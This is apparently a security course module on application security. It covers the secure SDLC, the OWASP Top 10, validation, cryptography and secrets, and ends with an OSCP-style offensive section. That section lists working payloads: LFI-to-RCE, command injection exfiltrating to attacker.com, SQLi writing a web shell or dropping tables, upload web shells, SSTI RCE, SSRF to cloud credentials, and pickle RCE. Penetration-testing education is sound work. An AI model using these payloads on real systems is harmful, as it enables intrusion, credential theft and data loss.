# 05 — Application Security

> Most breaches exploit application-layer vulnerabilities, not network firewalls. Secure code is not optional — it's the primary defense.

---

## Learning Objectives

- Integrate security into every phase of the SDLC
- Understand and defend against the OWASP Top 10
- Implement proper input validation, authentication, and secrets handling
- Apply cryptography correctly (and know when you're doing it wrong)
- Design secure APIs

---

## 5.1 — Secure SDLC

```mermaid
flowchart LR
    A[Requirements] --> B[Design]
    B --> C[Development]
    C --> D[Testing]
    D --> E[Deployment]
    E --> F[Operations]
    F --> A

    A1[Security requirements<br/>Abuse cases] -.-> A
    B1[Threat modeling<br/>Architecture review] -.-> B
    C1[Secure coding standards<br/>SAST, pre-commit hooks] -.-> C
    D1[DAST, penetration testing<br/>Dependency scanning] -.-> D
    E1[Secrets management<br/>Config hardening] -.-> E
    F1[Monitoring, patching<br/>Incident response] -.-> F
```

### Key Principle: Shift Left

Finding and fixing vulnerabilities earlier is exponentially cheaper:

| Phase Found | Relative Cost to Fix |
|:----------:|:-------------------:|
| Requirements | 1x |
| Design | 5x |
| Development | 10x |
| Testing | 25x |
| Production | 100x+ |

---

## 5.2 — OWASP Top 10 (2021)

| # | Vulnerability | Impact | Key Defense |
|:-:|-------------|--------|------------|
| A01 | Broken Access Control | Unauthorized data access, privilege escalation | Server-side authorization on every request |
| A02 | Cryptographic Failures | Data exposure, credential theft | TLS 1.3, AES-256, proper key management |
| A03 | Injection | Data theft, system compromise | Parameterized queries, input validation |
| A04 | Insecure Design | Fundamental architectural flaws | Threat modeling, secure design patterns |
| A05 | Security Misconfiguration | System compromise via defaults | Hardening checklists, IaC scanning |
| A06 | Vulnerable Components | Exploit via known CVEs | Dependency scanning, patching |
| A07 | Identity & Auth Failures | Account takeover | MFA, secure session management |
| A08 | Software & Data Integrity | Supply chain attacks, tampered updates | Code signing, SRI, artifact verification |
| A09 | Security Logging & Monitoring | Undetected breaches | Centralized logging, alerting |
| A10 | Server-Side Request Forgery | Internal network access, cloud metadata theft | Input validation, network restrictions |

---

## 5.3 — Input Validation

**Rule:** Never trust any input from any source — URL parameters, headers, cookies, request bodies, file uploads, and even data from your own database (it may have been tampered with).

### Validation Strategy

```mermaid
flowchart TD
    A[Input Received] --> B{Schema Valid?}
    B -->|No| C[Reject: 400 Bad Request]
    B -->|Yes| D{Type Correct?}
    D -->|No| C
    D -->|Yes| E{Length Within Bounds?}
    E -->|No| C
    E -->|Yes| F{Allowlist Match?}
    F -->|No| C
    F -->|Yes| G{Business Logic Valid?}
    G -->|No| C
    G -->|Yes| H[Accept and Process]
    H --> I[Output Encode for Context]
```

**Allowlist over blocklist:** Define what IS allowed, not what ISN'T. Blocklists always have gaps.

---

## 5.4 — Cryptography Essentials

| Use Case | Algorithm | Key Size | Notes |
|----------|----------|---------|-------|
| Symmetric encryption | AES-256-GCM | 256-bit | Authenticated encryption — preferred |
| Asymmetric encryption | RSA-OAEP | 2048+ bit | For key exchange; use ECC for performance |
| Digital signatures | Ed25519 or ECDSA P-256 | 256-bit | JWT signing, code signing |
| Password hashing | Argon2id | N/A | bcrypt as fallback; NEVER MD5/SHA for passwords |
| Data hashing | SHA-256 or SHA-3 | 256-bit | File integrity, checksums |
| Key derivation | HKDF or PBKDF2 | N/A | Derive multiple keys from one secret |
| TLS | TLS 1.3 | N/A | Minimum TLS 1.2; prefer 1.3 |

**Common cryptography mistakes:**
- Using ECB mode (patterns preserved)
- Using MD5 or SHA-1 for anything security-sensitive
- Rolling your own crypto
- Hardcoding encryption keys
- Not using authenticated encryption (AES-CBC without HMAC)

---

## 5.5 — Secrets Management

```mermaid
flowchart LR
    subgraph "❌ Bad Practices"
        B1[Hardcoded in source]
        B2[In .env files in git]
        B3[In CI/CD env vars<br/>visible in logs]
        B4[Shared via Slack/email]
    end

    subgraph "✅ Good Practices"
        G1[Secrets Manager<br/>AWS SM, Vault, GCP SM]
        G2[Short-lived credentials<br/>STS, OIDC federation]
        G3[Automatic rotation<br/>No human in the loop]
        G4[Audit logging<br/>Who accessed what, when]
    end
```

---

## 5.6 — Offensive Web Attacks (OSCP-Relevant)

> This section covers the **attacker's perspective** on web application vulnerabilities. These techniques are essential for penetration testing and the OSCP exam.

### Directory Traversal & File Inclusion

```mermaid
flowchart LR
    A[Attacker] -->|"../../etc/passwd"| B[Web Server]
    B --> C{Input Sanitised?}
    C -->|No| D[File Contents Returned]
    C -->|Yes| E[403 Forbidden]
    
    style D fill:#e74c3c,color:#fff
    style E fill:#27ae60,color:#fff
```

**Local File Inclusion (LFI):**

```bash
# Basic LFI — read system files via a vulnerable parameter
curl "http://target/page.php?file=../../../../etc/passwd"

# Null byte bypass (PHP < 5.3.4)
curl "http://target/page.php?file=../../../../etc/passwd%00"

# PHP filter wrapper — read source code as base64
curl "http://target/page.php?file=php://filter/convert.base64-encode/resource=config.php"
echo "PD9waHAg..." | base64 -d   # Reveals PHP source code

# PHP data wrapper — execute arbitrary PHP
curl "http://target/page.php?file=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4="

# Log poisoning → LFI to RCE
# Step 1: Inject PHP into access log via User-Agent
curl -A "<?php system(\$_GET['cmd']); ?>" "http://target/"
# Step 2: Include the log file
curl "http://target/page.php?file=/var/log/apache2/access.log&cmd=id"
```

**Remote File Inclusion (RFI):**

```bash
# Only works if allow_url_include = On (rare but critical when found)
curl "http://target/page.php?file=http://attacker.com/shell.txt"
```

| Technique | Vector | Prerequisite | Impact |
|-----------|--------|:------------:|--------|
| Directory traversal | Path manipulation | None | Read arbitrary files |
| LFI | Include local files | `include()` on user input | Read files, possible RCE |
| LFI → RCE (log poisoning) | Inject PHP into logs | LFI + writable log | Full RCE |
| LFI → RCE (PHP wrappers) | `php://input`, `data://` | LFI + wrappers enabled | Full RCE |
| RFI | Include remote files | `allow_url_include=On` | Full RCE |

### OS Command Injection

```bash
# Basic injection — ping with chained command
curl "http://target/lookup.php?ip=127.0.0.1;id"
curl "http://target/lookup.php?ip=127.0.0.1|whoami"
curl "http://target/lookup.php?ip=127.0.0.1%0aid"      # Newline injection

# Blind command injection — no output returned
# Time-based detection
curl "http://target/lookup.php?ip=127.0.0.1;sleep+5"    # Observe 5s delay

# Out-of-band exfiltration
curl "http://target/lookup.php?ip=127.0.0.1;curl+http://attacker.com/$(whoami)"
curl "http://target/lookup.php?ip=127.0.0.1;nslookup+$(whoami).attacker.com"
```

**Injection operators:**

| Operator | Behaviour | Example |
|----------|-----------|---------|
| `;` | Sequential execution | `127.0.0.1;id` |
| `\|` | Pipe output | `127.0.0.1\|id` |
| `\|\|` | Execute if first fails | `invalid\|\|id` |
| `&&` | Execute if first succeeds | `127.0.0.1&&id` |
| `` ` `` | Command substitution | `` 127.0.0.1`id` `` |
| `$()` | Command substitution | `127.0.0.1$(id)` |
| `%0a` | Newline | `127.0.0.1%0aid` |

### SQL Injection — Advanced Techniques

```sql
-- UNION-based: determine column count
' ORDER BY 1-- -
' ORDER BY 2-- -
' ORDER BY 3-- -    ← errors here = 2 columns

-- UNION: extract data
' UNION SELECT username, password FROM users-- -

-- Blind Boolean-based
' AND (SELECT SUBSTRING(username,1,1) FROM users LIMIT 1)='a'-- -

-- Blind Time-based
' AND IF(SUBSTRING(database(),1,1)='a', SLEEP(5), 0)-- -

-- Second-order SQLi: inject payload that's stored, then triggered later
-- Registration: username = admin'-- -
-- Later query: SELECT * FROM users WHERE username='admin'-- -'

-- Stacked queries (if supported — MySQL requires special config)
'; DROP TABLE users;-- -

-- SQLi to RCE (MySQL with FILE privilege)
' UNION SELECT "<?php system($_GET['cmd']); ?>" INTO OUTFILE '/var/www/html/shell.php'-- -
```

### File Upload Attacks

```bash
# Bypass extension blacklist
shell.php.jpg                    # Double extension
shell.pHp                       # Case variation
shell.php%00.jpg                # Null byte (older systems)
shell.php\x00.jpg               # Null byte (binary)
shell.phtml                     # Alternative PHP extension
shell.php5                      # PHP5 extension

# Bypass Content-Type check
curl -F "file=@shell.php;type=image/jpeg" http://target/upload

# Bypass magic bytes check — prepend PNG header to PHP file
printf '\x89PNG\r\n\x1a\n' > shell.php.png
echo '<?php system($_GET["cmd"]); ?>' >> shell.php.png

# After upload: access web shell
curl "http://target/uploads/shell.php?cmd=id"
```

### Server-Side Template Injection (SSTI)

```python
# Detection — inject mathematical expression
{{7*7}}          # Returns 49 = Jinja2, Twig
${7*7}           # Returns 49 = FreeMarker, Mako
<%= 7*7 %>       # Returns 49 = ERB (Ruby)
#{7*7}           # Returns 49 = Java EL

# Exploitation — Jinja2 (Python)
# Read /etc/passwd
{{ ''.__class__.__mro__[1].__subclasses__()[407]('/etc/passwd').read() }}

# RCE via Jinja2
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}

# Exploitation — Twig (PHP)
{{['id']|filter('system')}}
```

### Server-Side Request Forgery (SSRF)

```bash
# Basic SSRF — access internal services
curl "http://target/fetch?url=http://127.0.0.1:8080/admin"

# Access cloud metadata (AWS)
curl "http://target/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"

# SSRF with protocol smuggling
curl "http://target/fetch?url=file:///etc/passwd"
curl "http://target/fetch?url=gopher://127.0.0.1:6379/_SET+pwned+true"

# Bypasses
http://127.1/               # Shortened localhost
http://0x7f000001/          # Hex IP
http://2130706433/          # Decimal IP
http://[::1]/               # IPv6 localhost
http://target@127.0.0.1/    # URL with username
```

### Insecure Deserialisation

```python
# Python pickle RCE
import pickle, base64, os

class Exploit:
    def __reduce__(self):
        return (os.system, ('id',))

payload = base64.b64encode(pickle.dumps(Exploit())).decode()
print(payload)
# Send payload to endpoint that deserialises user input
```

```java
// Java deserialisation — use ysoserial to generate payloads
// java -jar ysoserial.jar CommonsCollections1 "id" > payload.bin
// Then send payload.bin to vulnerable endpoint
```

---

## Examples

| File | Description |
|------|-------------|
| [vulnerable-app-analysis.md](examples/vulnerable-app-analysis.md) | Analyze vulnerabilities in a sample web application |
| [secure-api-example.yaml](examples/secure-api-example.yaml) | OpenAPI spec with security best practices |
| [input-validation-patterns.md](examples/input-validation-patterns.md) | Input validation patterns for common data types |
| [web-attack-techniques.md](examples/web-attack-techniques.md) | OSCP-focused offensive web attack cheat sheet |

---

**Next → [06 - Cloud Security](../06-cloud-security/README.md)**
